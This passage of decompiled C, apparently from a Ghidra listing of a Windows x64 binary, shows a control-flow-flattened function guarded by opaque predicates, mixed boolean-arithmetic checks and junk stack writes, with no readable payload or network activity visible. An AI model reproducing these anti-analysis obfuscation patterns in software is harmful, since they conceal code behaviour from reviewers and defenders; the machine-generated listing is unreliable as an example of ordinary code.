                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x1400115b7;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0xa4cf8c0f;
                uVar40 = (*puVar13 ^ 0xb86be2a0) * -0x61c8864f;
                uVar40 = uVar40 ^ uVar40 >> 7;
                *pdVar27 = (double)(int)uVar40;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0x2b;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 0xf;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 100;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x32;
                uVar36 = CONCAT44(uVar40,uVar40);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140011611;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              uVar40 = 0x14752ff;
              if (((local_50 ^ (uint)&local_49 ^ 0x1428) * -0x5689ec65 >> 0xc & 1) == 0) {
                uVar40 = 0xebdccaa2;
              }
              local_80 = ((local_48 ^ 0x99f1c3f) * 0x422f9c80 ^
                         (local_48 ^ 0x99f1c3f) * -0x417ba0c7 >> 0xd) ==
                         ((local_48 ^ 0x99f1c3f) * 0x422f9c80 ^
                         (local_48 ^ 0x99f1c3f) * -0x417ba0c7 >> 0xd) + 1;
              puVar13 = local_68;
              if ((bool)local_80) {
                puVar13 = local_60;
              }
              *puVar13 = uVar40;
              local_1e0 = 0x14001635b;
              uVar23 = local_74;
              uVar40 = local_58;
            }
            else {
              iVar30 = local_44 * 2;
              iVar37 = local_44 * local_44;
              iVar41 = local_44 * local_44;
              bVar42 = iVar30 * iVar30 * iVar30 * iVar30 * iVar30 ==
                       iVar37 * iVar37 * local_44 + iVar41 * iVar41 * local_44 +
                       iVar37 * iVar37 * local_44 * 5 + iVar37 * local_44 * iVar41 * 10 +
                       iVar37 * iVar41 * local_44 * 10 + local_44 * iVar41 * iVar41 * 5;
              uVar12 = local_44 + 0x81c5fb94 ^ 0x8044b101;
              uVar26 = local_44 + 0x81c5fb94 ^ 0x8044b101;
              if ((((local_44 ^ (uint)&local_49) + 0x532febf7 ^ 0x37f95) * 0x64a31800 >> 0x11 & 1)
                  == 0) {
                bVar42 = bVar42 && (uVar12 * 0xa54a800 | uVar12 * 0x1814a95 >> 0x15) ==
                                   (uVar26 * 0xa54a800 | uVar26 * 0x1814a95 >> 0x15);
              }
              uVar12 = local_44 + 0x377f7897 ^ 0x16bcdfb2;
              uVar26 = local_44 + 0x377f7897 ^ 0x16bcdfb2;
              local_74 = uVar23;
              local_6c = uVar31;
              local_58 = uVar40;
              if (!(bool)((bVar42 | ((local_44 ^ 0xce5b2d57) * -0x54239b80 ^
                                    (local_44 ^ 0xce5b2d57) * 0x557b8c9 >> 0xd) ==
                                    ((local_44 ^ 0xce5b2d57) * -0x54239b80 ^
                                    (local_44 ^ 0xce5b2d57) * 0x557b8c9 >> 0xd) + 1) &
                         (bVar42 | (uVar12 * 0x1d392800 | uVar12 * 0x21c3a725 >> 0x15) ==
                                   (uVar26 * 0x1d392800 | uVar26 * 0x21c3a725 >> 0x15)))) {
                *(undefined8 *)(puVar28 + -8) = 0x140013751;
                lVar14 = FUN_1400a69b0();
                lVar14 = -lVar14;
                puVar13 = (uint *)(puVar28 + lVar14);
                *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140013761;
                lVar15 = FUN_1400a69b0();
                lVar15 = -lVar15;
                pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
                *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140013771;
                lVar16 = FUN_1400a69b0();
                lVar16 = -lVar16;
                *puVar13 = 0xc2ffdd7d;
                uVar31 = (*puVar13 ^ 0xb7c1e890) * -0x61c8864f;
                uVar31 = uVar31 ^ uVar31 >> 7;
                *pdVar27 = (double)(int)uVar31;
                *puVar13 = (uint)(longlong)*pdVar27;
                puVar28[lVar16 + lVar15 + lVar14] = 0x20;
                puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x4c;
                puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x45;
                puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x3a;
                uVar36 = CONCAT44(uVar31,uVar31);
                *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x1400137cb;
                lVar17 = FUN_1400a69b0();
                *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
                puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
              }
              local_12c = uVar34 + 1;
              uVar34 = 0x32fdcd53;
              if (local_12c < local_140) {
                uVar34 = 0xf28e06d2;
              }
              uVar31 = local_48 ^ 0x141874a9;
              uVar40 = local_48 ^ 0x141874a9;
              local_c4 = uVar31 + 0x5f321a70 + (uVar31 ^ uVar31 + 0x5f321a70) * 0x5f321a71 ==
                         uVar40 + 0x5f321a71 + (uVar40 ^ uVar40 + 0x5f321a70) * 0x5f321a71;
              puVar13 = local_68;
              if ((bool)local_c4) {
                puVar13 = local_60;
              }
              *puVar13 = uVar34;
              local_208 = 0x14001635b;
              uVar23 = local_74;
              uVar40 = local_58;
              uVar31 = local_6c;
              uVar34 = local_12c;
            }
          }
          if (uVar12 != 1) break;
          uVar12 = local_48 + 0xe6b9b127 ^ 0x60af64d4;
          uVar26 = local_48 + 0xe6b9b127 ^ 0x60af64d4;
          local_104 = (uVar12 * -0x49506800 | uVar12 * -0x79e92a0d >> 0x15) ==
                      (uVar26 * -0x49506800 | uVar26 * -0x79e92a0d >> 0x15) + 1;
          puVar13 = local_68;
          if ((bool)local_104) {
            puVar13 = local_60;
          }
          uVar12 = (*puVar13 ^ 0x2b31266f) * -0x79d4d887 + 0x16867668;
          uVar12 = (uVar12 * 0x1000 | uVar12 >> 0x14) ^ 0xf22192f0;
          if (uVar12 == 0x903434d3) {
            uVar12 = (local_44 ^ (uint)&local_49) + 0xbe538c41 ^ 0x27d7105d;
            DAT_1400c3820 = DAT_1400c3820 + (uVar12 * 0x24e0e800 | uVar12 * -0x667b63e3 >> 0x15);
            uVar12 = local_44 + 0x2c71e258 ^ 0x20287573;
            uVar26 = local_44 + 0x2c71e258 ^ 0x20287573;
            uVar25 = local_44 ^ (uint)&local_49 ^ 0x6c07d9d9;
            bVar18 = (byte)(uVar25 + 0xf3d05734 + (uVar25 ^ uVar25 + 0xf3d05734) * -0xc2fa8cb >>
                           0x1c) |
                     (uVar12 * -0x3346a800 | uVar12 * 0xc59972b >> 0x15) ==
                     (uVar26 * -0x3346a800 | uVar26 * 0xc59972b >> 0x15);
            if (((bVar18 | ((local_44 ^ 0xbfe8a965) * -0x53a6d580 ^
                           (local_44 ^ 0xbfe8a965) * 0x758b255 >> 0xd) ==
                           ((local_44 ^ 0xbfe8a965) * -0x53a6d580 ^
                           (local_44 ^ 0xbfe8a965) * 0x758b255 >> 0xd) + 1) &
                 (bVar18 | ((local_44 ^ 0x6fd2e1bc) * -0xf5ae80 ^
                           (local_44 ^ 0x6fd2e1bc) * 0x1bfe14a3 >> 0xd) ==
                           ((local_44 ^ 0x6fd2e1bc) * -0xf5ae80 ^
                           (local_44 ^ 0x6fd2e1bc) * 0x1bfe14a3 >> 0xd)) & 1) == 0) {
              *(undefined8 *)(puVar28 + -8) = 0x140012fce;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140012fde;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140012fee;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0xed0087f0;
              uVar12 = (*puVar13 ^ 0x673f1557) * -0x61c8864f;
              uVar12 = uVar12 ^ uVar12 >> 7;
              *pdVar27 = (double)(int)uVar12;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x79;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x58;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x21;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x41;
              uVar36 = CONCAT44(uVar12,uVar12);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140013048;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            puVar10 = PTR_FUN_1400a7f60;
            local_110[0] = (int)local_110 + 0x43fa4a5;
            *(undefined8 *)(puVar28 + -0x28) = 0x1400130c9;
            cVar11 = (*(code *)puVar10)();
            uVar12 = 0x1fa2a17c;
            if (cVar11 != '\0') {
              uVar12 = 0xb444060b;
            }
            uVar26 = local_48 + 0x40cf70c ^ 0xa8346ccc;
            uVar25 = local_48 + 0x40cf70c ^ 0xa8346ccc;
            puVar13 = local_68;
            if ((uVar26 * -0x3b21f800 | uVar26 * -0x53c7643f >> 0x15) ==
                (uVar25 * -0x3b21f800 | uVar25 * -0x53c7643f >> 0x15) + 1) {
              puVar13 = local_60;
            }
            *puVar13 = uVar12;
            local_1b8 = 0x14001635b;
          }
          else if (uVar12 == 0xbc1de155) {
            uVar12 = (local_50 ^ (uint)&local_49 ^ 0x27103a98) * -0x1e9045d5;
            local_e4 = ((uVar12 >> 0x17 ^ uVar12 >> 3) & 1) == 0;
            uVar12 = 0x58714ef8;
            if ((bool)local_e4) {
              uVar12 = 0xdcd9b7b3;
            }
            uVar26 = local_48 + 0x8cd40a1 ^ 0xff62de75;
            uVar25 = local_48 + 0x8cd40a1 ^ 0xff62de75;
            puVar13 = local_68;
            if ((uVar26 * 0x7cf6a800 | uVar26 * -0x850612b >> 0x15) ==
                (uVar25 * 0x7cf6a800 | uVar25 * -0x850612b >> 0x15) + 1) {
              puVar13 = local_60;
            }
            *puVar13 = uVar12;
            local_200 = 0x14001635b;
          }
          else if (uVar12 == 0xdb307750) {
            uVar12 = (local_44 ^ (uint)&local_49) + 0xd18cbf4 ^ 0xf73894cd;
            uVar25 = DAT_1400c3820 + (uVar12 * 0x2f9c800 | uVar12 * -0x5dfa0c7 >> 0x15);
            uVar38 = (ulonglong)local_44 * 0x3f;
            uVar21 = (ulonglong)local_44 * 0x1b;
            uVar20 = (ulonglong)DAT_1400c3820 * 0x18;
            uVar39 = uVar38 + uVar21 + uVar20;
            auVar5._8_8_ = 0;
            auVar5._0_8_ = uVar39;
            uVar35 = uVar38 % 0x1fd + uVar21 % 0x1fd + uVar20 % 0x1fd;
            auVar6._8_8_ = 0;
            auVar6._0_8_ = uVar35;
            bVar42 = uVar39 % 0xfb == (uVar38 % 0xfb + uVar21 % 0xfb + uVar20 % 0xfb) % 0xfb &&
                     (((int)uVar39 + SUB164(auVar5 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                      (int)uVar35 + SUB164(auVar6 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU
                     ) == 0;
            uVar12 = local_44 + 0x8b84ed83 ^ 0x39304e05;
            uVar26 = local_44 + 0x8b84ed83 ^ 0x39304e05;
            if (((local_44 ^ (uint)&local_49 ^ 0x3bab31) * -0xeef436d >> 0x17 & 1) == 0) {
              bVar42 = bVar42 && (uVar12 * -0x5ae3c800 | uVar12 * -0x4d4b5c79 >> 0x15) ==
                                 (uVar26 * -0x5ae3c800 | uVar26 * -0x4d4b5c79 >> 0x15);
            }
            uVar12 = local_44 + 0x38db23ce ^ 0x2883f8cd;
            uVar26 = local_44 + 0x38db23ce ^ 0x2883f8cd;
            uVar33 = local_44 + 0xa55259a1 ^ 0xd1895c1e;
            uVar24 = local_44 + 0xa55259a1 ^ 0xd1895c1e;
            DAT_1400c3820 = uVar25;
            local_70 = uVar34;
            local_6c = uVar31;
            local_58 = uVar40;
            if (!(bool)((bVar42 | (uVar12 * -0x3927e800 | uVar12 * 0x1058db03 >> 0x15) ==
                                  (uVar26 * -0x3927e800 | uVar26 * 0x1058db03 >> 0x15) + 1) &
                       (bVar42 | (uVar33 * -0x27d20800 | uVar33 * 0x74db05bf >> 0x15) ==
                                 (uVar24 * -0x27d20800 | uVar24 * 0x74db05bf >> 0x15)))) {
              *(undefined8 *)(puVar28 + -8) = 0x14001473c;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x14001474c;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x14001475c;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0x336a9320;
              uVar34 = (*puVar13 ^ 0xfd7951f4) * -0x61c8864f;
              uVar34 = uVar34 ^ uVar34 >> 7;
              *pdVar27 = (double)(int)uVar34;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x53;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x3c;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x3f;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x46;
              uVar36 = CONCAT44(uVar34,uVar34);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x1400147b6;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            local_130 = local_11c + 1;
            uVar34 = 0x31122a0f;
            if (local_130 < local_13c) {
              uVar34 = 0xf7dfe289;
            }
            uVar31 = local_48 + 0x4bc7d87d ^ 0x6a50ccb4;
            uVar40 = local_48 + 0x4bc7d87d ^ 0x6a50ccb4;
            local_dc = (uVar31 * -0x4759b800 | uVar31 * 0x219714c9 >> 0x15) ==
                       (uVar40 * -0x4759b800 | uVar40 * 0x219714c9 >> 0x15) + 1;
            puVar13 = local_68;
            if ((bool)local_dc) {
              puVar13 = local_60;
            }
            *puVar13 = uVar34;
            local_1e8 = 0x14001635b;
            uVar40 = local_58;
            uVar31 = local_6c;
            uVar34 = local_70;
            local_11c = local_130;
          }
          else if (uVar12 == 0x2bc54b57) {
            uVar25 = (uint)&local_49;
            uVar12 = local_44 ^ uVar25 ^ 0x128134a1;
            uVar26 = local_44 ^ uVar25 ^ 0x1e46a05c;
            uVar38 = (((ulonglong)&local_49 & 0xffffffff) +
                     (ulonglong)((uVar12 * -0x1238880 ^ uVar12 * -0x6024711 >> 0xd) & 0x3ff) * 0x1fd
                     ) * 9;
            uVar20 = ((ulonglong)local_44 +
                     (ulonglong)
                     (uVar26 + 0x8defbb38 + (uVar26 ^ uVar26 + 0x8defbb38) * -0x721044c7 & 0x3ff) *
                     0x1fd) * 0x1e;
            bVar42 = (uVar38 + uVar20) % 0x1fd == (uVar38 % 0x1fd + uVar20 % 0x1fd) % 0x1fd;
            if ((((local_44 ^ uVar25) + 0xcb72892 ^ 0x64f3ca7) * 0x42f81435 >> 0x1a & 1) == 0) {
              bVar42 = bVar42 && ((local_44 ^ 0xc6c92a9f) * -0x2eff3e80 ^
                                 (local_44 ^ 0xc6c92a9f) * -0x3e5dfe7d >> 0xd) ==
                                 ((local_44 ^ 0xc6c92a9f) * -0x2eff3e80 ^
                                 (local_44 ^ 0xc6c92a9f) * -0x3e5dfe7d >> 0xd);
            }
            uVar12 = local_44 ^ 0x3d464121;
            uVar26 = local_44 ^ 0x3d464121;
            if (!(bool)((bVar42 | ((local_44 ^ 0x8cfbc9e9) * -0x50cb1580 ^
                                  (local_44 ^ 0x8cfbc9e9) * 0x175e69d5 >> 0xd) ==
                                  ((local_44 ^ 0x8cfbc9e9) * -0x50cb1580 ^
                                  (local_44 ^ 0x8cfbc9e9) * 0x175e69d5 >> 0xd) + 1) &
                       (bVar42 | uVar12 + 0xa51df727 + (uVar12 ^ uVar12 + 0xa51df727) * -0x5ae208d9
                                 == uVar26 + 0xa51df727 +
                                    (uVar26 ^ uVar26 + 0xa51df727) * -0x5ae208d9))) {
              *(undefined8 *)(puVar28 + -8) = 0x14001231d;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x14001232d;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x14001233d;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0xd4353066;
              uVar12 = (*puVar13 ^ 0x63b822c6) * -0x61c8864f;
              uVar12 = uVar12 ^ uVar12 >> 7;
              *pdVar27 = (double)(int)uVar12;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x48;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x1a;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x60;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0xf;
              uVar36 = CONCAT44(uVar12,uVar12);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140012397;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            uVar26 = local_50 ^ (uint)&local_49 ^ 0x122689e5;
            uVar12 = 0x4b4aac28;
            if (((uVar26 + 0xdf31aa57) - (uVar26 ^ uVar26 + 0xdf31aa57) >> 2 & 1) == 0) {
              uVar12 = 0x2c901a6d;
            }
            uVar26 = local_48 + 0x9335d6b5 ^ 0xa2729250;
            uVar25 = local_48 + 0x9335d6b5 ^ 0xa2729250;
            puVar13 = local_68;
            if ((uVar26 * 0x3a272800 | uVar26 * 0x314744e5 >> 0x15) ==
                (uVar25 * 0x3a272800 | uVar25 * 0x314744e5 >> 0x15) + 1) {
              puVar13 = local_60;
            }
            *puVar13 = uVar12;
            local_210 = 0x14001635b;
          }
          else if (uVar12 == 0x34ef2304) {
            uVar12 = (uint)&local_49;
            iVar37 = local_44 + uVar12;
            iVar30 = local_44 * local_44;
            iVar41 = uVar12 * uVar12;
            bVar42 = iVar37 * iVar37 * iVar37 * iVar37 * iVar37 ==
                     iVar30 * iVar30 * local_44 + iVar41 * iVar41 * uVar12 +
                     iVar30 * iVar30 * uVar12 * 5 + iVar30 * local_44 * iVar41 * 10 +
                     iVar30 * iVar41 * uVar12 * 10 + local_44 * iVar41 * iVar41 * 5;
            uVar12 = local_44 ^ uVar12 ^ 0xa96c6604;
            if ((uVar12 + 0x1a4e8bf0 + (uVar12 ^ uVar12 + 0x1a4e8bf0) * 0x1a4e8bf1 >> 5 & 1) == 0) {
              bVar42 = bVar42 && ((local_44 ^ 0x9522a74e) * 0x2ba54c80 ^
                                 (local_44 ^ 0x9522a74e) * 0x2c574a99 >> 0xd) ==
                                 ((local_44 ^ 0x9522a74e) * 0x2ba54c80 ^
                                 (local_44 ^ 0x9522a74e) * 0x2c574a99 >> 0xd);
            }
            local_6c = uVar31;
            local_58 = uVar40;
            if (!(bool)((bVar42 | ((local_44 ^ 0xdb2c081f) * 0x34bd5380 ^
                                  (local_44 ^ 0xdb2c081f) * -0x6d968559 >> 0xd) ==
                                  ((local_44 ^ 0xdb2c081f) * 0x34bd5380 ^
                                  (local_44 ^ 0xdb2c081f) * -0x6d968559 >> 0xd) + 1) &
                       (bVar42 | ((local_44 ^ 0x72dd3e0a) * -0x109f5880 ^
                                 (local_44 ^ 0x72dd3e0a) * 0x49dec14f >> 0xd) ==
                                 ((local_44 ^ 0x72dd3e0a) * -0x109f5880 ^
                                 (local_44 ^ 0x72dd3e0a) * 0x49dec14f >> 0xd)))) {
              *(undefined8 *)(puVar28 + -8) = 0x140012cfe;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140012d0e;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140012d1e;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0xe8ec7eb4;
              uVar31 = (*puVar13 ^ 0xf1287ba2) * -0x61c8864f;
              uVar31 = uVar31 ^ uVar31 >> 7;
              *pdVar27 = (double)(int)uVar31;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x72;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x3b;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x37;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x3e;
              uVar36 = CONCAT44(uVar31,uVar31);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140012d78;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            uVar31 = local_48 ^ 0x19caea66;
            uVar40 = local_48 ^ 0x19caea66;
            local_a8 = uVar31 + 0xed744dd7 + (uVar31 ^ uVar31 + 0xed744dd7) * -0x128bb229 ==
                       uVar40 + 0xed744dd8 + (uVar40 ^ uVar40 + 0xed744dd7) * -0x128bb229;
            puVar13 = local_68;
            if ((bool)local_a8) {
              puVar13 = local_60;
            }
            *puVar13 = 0x2c901a6d;
            local_228 = 0x14001635b;
            uVar40 = local_58;
            uVar31 = local_6c;
          }
          else if (uVar12 == 0x4ebdd444) {
            uVar12 = local_48 + 0x95239b29 ^ 0x85d67d6b;
            uVar26 = local_48 + 0x95239b29 ^ 0x85d67d6b;
            puVar13 = local_68;
            if ((uVar12 * -0x50cde800 | uVar12 * 0x10f5e643 >> 0x15) ==
                (uVar26 * -0x50cde800 | uVar26 * 0x10f5e643 >> 0x15) + 1) {
              puVar13 = local_60;
            }
            *puVar13 = 0x5d969f7c;
            local_1f0 = 0x14001635b;
          }
          else {
            uVar26 = local_44 + 0x57659209 ^ 0x95417c47;
            uVar25 = local_44 + 0x57659209 ^ 0x95417c47;
            uVar12 = (local_44 ^ (uint)&local_49 ^ 0xeafe9ef1) * 0x7a1bbdf1;
            if ((((uVar12 >> 0x15 ^ uVar12 >> 1) & 1) == 0 &&
                (uVar26 * 0x27727800 | uVar26 * -0x3ddb11b1 >> 0x15) !=
                (uVar25 * 0x27727800 | uVar25 * -0x3ddb11b1 >> 0x15)) &&
                (((local_44 ^ 0xf2b46e79) * -0x5ad26f80 ^
                 (local_44 ^ 0xf2b46e79) * 0x1f4a5b21 >> 0xd) !=
                 ((local_44 ^ 0xf2b46e79) * -0x5ad26f80 ^
                 (local_44 ^ 0xf2b46e79) * 0x1f4a5b21 >> 0xd) + 1 ||
                ((local_44 ^ 0x5f0ea0cf) * -0x3a72d380 ^ (local_44 ^ 0x5f0ea0cf) * -0x874e5a7 >> 0xd
                ) != ((local_44 ^ 0x5f0ea0cf) * -0x3a72d380 ^
                     (local_44 ^ 0x5f0ea0cf) * -0x874e5a7 >> 0xd))) {
              *(undefined8 *)(puVar28 + -8) = 0x1400128f7;
              lVar14 = FUN_1400a69b0();
              lVar14 = -lVar14;
              puVar13 = (uint *)(puVar28 + lVar14);
              *(undefined8 *)(puVar28 + lVar14 + -8) = 0x140012907;
              lVar15 = FUN_1400a69b0();
              lVar15 = -lVar15;
              pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
              *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x140012917;
              lVar16 = FUN_1400a69b0();
              lVar16 = -lVar16;
              *puVar13 = 0x4e9ecf5b;
              uVar12 = (*puVar13 ^ 0xdebe4c1e) * -0x61c8864f;
              uVar12 = uVar12 ^ uVar12 >> 7;
              *pdVar27 = (double)(int)uVar12;
              *puVar13 = (uint)(longlong)*pdVar27;
              puVar28[lVar16 + lVar15 + lVar14] = 0x43;
              puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x17;
              puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x4c;
              puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x2f;
              uVar36 = CONCAT44(uVar12,uVar12);
              *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140012971;
              lVar17 = FUN_1400a69b0();
              *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
              puVar28 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
            }
            local_128 = uVar40 + 1;
            uVar40 = local_48 ^ 0xe063f94b ^ local_48 ^ 0x66cc9dff;
            if (local_128 < uVar23) {
              uVar40 = local_48 ^ 0xd2d35969 ^ local_48 ^ 0xee097e03;
            }
            puVar13 = local_68;
            if (((local_48 ^ 0xf4cb0b8) * 0x7b80fc80 ^ (local_48 ^ 0xf4cb0b8) * 0x16f701f9 >> 0xd)
                == ((local_48 ^ 0xf4cb0b8) * 0x7b80fc80 ^ (local_48 ^ 0xf4cb0b8) * 0x16f701f9 >> 0xd
                   ) + 1) {
              puVar13 = local_60;
            }
            *puVar13 = uVar40;
            uVar40 = local_128;
          }
        }
        uVar25 = (uint)&local_49;
        uVar12 = local_44 ^ uVar25 ^ 0xbb4b25a2;
        uVar26 = DAT_1400c3820 + (uVar12 * 0x10615b80 ^ uVar12 * 0x2420c2b7 >> 0xd);
        uVar38 = ((ulonglong)&local_49 & 0xffffffff) * 0x16;
        uVar20 = (ulonglong)local_44 * 0xf;
        uVar39 = (ulonglong)DAT_1400c3820 * 0x32;
        uVar35 = uVar38 + uVar20 + uVar39;
        uVar21 = uVar38 % 0x1fd + uVar20 % 0x1fd + uVar39 % 0x1fd;
        auVar9._8_8_ = 0;
        auVar9._0_8_ = uVar21;
        bVar42 = uVar35 % 0xfb == (uVar38 % 0xfb + uVar20 % 0xfb + uVar39 % 0xfb) % 0xfb &&
                 (((int)uVar35 + (int)(uVar35 / 0x1fd) * -0x1fd ^
                  (int)uVar21 + SUB164(auVar9 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) ==
                 0;
        uVar12 = (local_44 ^ uVar25 ^ 0x60f817fe) * 0x2b73c2e1;
        if (((uVar12 >> 0x19 ^ uVar12 >> 5) & 1) == 0) {
          bVar42 = bVar42 && ((local_44 ^ 0x32f29a0b) * -0x15051080 ^
                             (local_44 ^ 0x32f29a0b) * -0x262a0a21 >> 0xd) ==
                             ((local_44 ^ 0x32f29a0b) * -0x15051080 ^
                             (local_44 ^ 0x32f29a0b) * -0x262a0a21 >> 0xd);
        }
        uVar12 = local_44 ^ 0x37ec2180;
        uVar25 = local_44 ^ 0x37ec2180;
        puVar29 = puVar28;
        DAT_1400c3820 = uVar26;
        local_70 = uVar34;
        local_6c = uVar31;
        local_58 = uVar40;
        if (!(bool)((bVar42 | ((local_44 ^ 0xb048f28) * 0x668f9e80 ^
                              (local_44 ^ 0xb048f28) * -0x3332e0c3 >> 0xd) ==
                              ((local_44 ^ 0xb048f28) * 0x668f9e80 ^
                              (local_44 ^ 0xb048f28) * -0x3332e0c3 >> 0xd) + 1) &
                   (bVar42 | uVar12 + 0x47cb36a8 + (uVar12 ^ uVar12 + 0x47cb36a8) * 0x47cb36a9 ==
                             uVar25 + 0x47cb36a8 + (uVar25 ^ uVar25 + 0x47cb36a8) * 0x47cb36a9))) {
          *(undefined8 *)(puVar28 + -8) = 0x140016198;
          lVar14 = FUN_1400a69b0();
          lVar14 = -lVar14;
          puVar13 = (uint *)(puVar28 + lVar14);
          *(undefined8 *)(puVar28 + lVar14 + -8) = 0x1400161a8;
          lVar15 = FUN_1400a69b0();
          lVar15 = -lVar15;
          pdVar27 = (double *)(puVar28 + lVar15 + lVar14);
          *(undefined8 *)(puVar28 + lVar15 + lVar14 + -8) = 0x1400161b8;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          *puVar13 = 0xee3c7e44;
          uVar34 = (*puVar13 ^ 0xeb905527) * -0x61c8864f;
          uVar34 = uVar34 ^ uVar34 >> 7;
          *pdVar27 = (double)(int)uVar34;
          *puVar13 = (uint)(longlong)*pdVar27;
          puVar28[lVar16 + lVar15 + lVar14] = 0x2a;
          puVar28[lVar16 + lVar15 + lVar14 + 1] = 0x20;
          puVar28[lVar16 + lVar15 + lVar14 + 2] = 0x18;
          puVar28[lVar16 + lVar15 + lVar14 + 3] = 0x61;
          uVar36 = CONCAT44(uVar34,uVar34);
          *(undefined8 *)(puVar28 + lVar16 + lVar15 + lVar14 + -8) = 0x140016212;
          lVar17 = FUN_1400a69b0();
          puVar29 = puVar28 + -lVar17 + lVar16 + lVar15 + lVar14;
